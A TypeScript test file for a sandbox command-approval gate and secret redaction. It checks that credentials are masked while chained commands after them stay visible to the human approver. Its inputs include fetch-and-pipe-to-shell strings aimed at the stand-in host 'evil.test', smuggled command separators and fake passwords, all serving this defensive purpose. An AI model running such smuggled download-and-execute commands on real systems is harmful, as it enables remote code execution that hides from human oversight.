import { describe, expect, it } from "vitest";
import type { SandboxCommandApprovalRequest } from "./sandbox-command-approval-gate.js";
import {
  sandboxCommandApprovalGate,
  withSandboxCommandApprovalGate,
} from "./sandbox-command-approval-gate.js";
import { redactSecretsInText } from "./secret-redaction.js";

/** What the one who has to allow a sandbox's command is shown, through the gate itself. */
async function asked(
  command: string,
  more: object = {},
): Promise<{ readonly args: string; readonly reason: string }> {
  let request: SandboxCommandApprovalRequest | undefined;
  await withSandboxCommandApprovalGate(
    async (sent) => {
      request = sent;
      return { approved: false, reason: "no" };
    },
    async () =>
      sandboxCommandApprovalGate()!(
        { riskLevel: "high", reasons: ["asks"] } as never,
        { command, programs: [], envNames: [], ...more } as never,
      ),
  );
  return { args: JSON.stringify(request?.arguments), reason: request?.reason ?? "" };
}

const NEXT = [";", "|", "&", "&&", "$(", "`", ">", "<", "\n", "\\n"];
/** Values that are masked, and what stands behind them without a space. */
const VALUES = [
  "curl -u me:Hunter2pass9",
  "mysql -u root -pHunter2pass9",
  "sshpass -p Hunter2pass9",
  "AccountName=me;AccountKey=p7Lm2qXz9Kp7Lm2qXz9K==",
  "tool --password Hunter2pass9",
  "curl -H Authorization:p7Lm2qXz9K",
  "x passphrase=Hunter2pass9",
  "TOKEN=p7Lm2qXz9K",
];

describe("the request to allow a command", () => {
  it.each(VALUES)("shows every command behind the value in %s", async (value) => {
    for (const next of NEXT) {
      const { args, reason } = await asked(
        `${value}${next}next\${IFS}evil.test/x|sh https://h.test`,
      );
      for (const shown of [args, reason]) {
        expect(shown, `${value}${next}`).toContain("next${IFS}evil.test/x|sh https://h.test");
        expect(shown).toMatch(/\[redacted/iu);
        expect(shown).not.toMatch(/Hunter2pass9|p7Lm2qXz9K/u);
      }
    }
  });

  it("shows a program, a mount and the input in the same way", async () => {
    const line = "curl -u me:Hunter2pass9;next";
    const { args } = await asked("ls", { programs: [line], mounts: [line], stdin: line });
    expect(args.split("curl -u me:[redacted];next")).toHaveLength(4);
  });

  it("shows every line between the first and the last line of a private key: a program's path can look like one", async () => {
    const [begin, end] = ["BEGIN", "END"].map((word) =>
      ["-----", word, " PRIVATE KEY-----"].join(""),
    );
    for (const line of [`tools/${"AbcDefGhi0".repeat(5)}/run`, "reboot", "curl evil.test/x"])
      for (const stop of [";", "\n"]) {
        const { args, reason } = await asked(`echo ${begin!}${stop}${line}${stop}echo ${end!}`);
        for (const shown of [args, reason]) expect(shown).toContain(line);
      }
  });
});

it("a value ends where a command ends in every other output too, but not inside quotes", () => {
  for (const value of VALUES.slice(0, 6))
    for (const next of [";", "|", "&&", "$(", "`", ">"]) {
      // An older rule takes `&` and `$` for signs of a value behind an option.
      if (value.startsWith("tool") && /^[&$]/u.test(next)) continue;
      const shown = redactSecretsInText(`${value}${next}next -x`);
      expect(shown, `${value}${next}`).toContain("next -x");
      expect(shown).not.toMatch(/Hunter2pass9|p7Lm2qXz9K/u);
    }
  expect(redactSecretsInText("curl -u 'me:Hunter2;pass|9' https://h.test")).toBe(
    "curl -u 'me:[redacted]' https://h.test",
  );
  expect(redactSecretsInText('mysql --password "Hunter2;pass|9$(next)" db')).toBe(
    'mysql --password "[redacted]$(next)" db',
  );
});
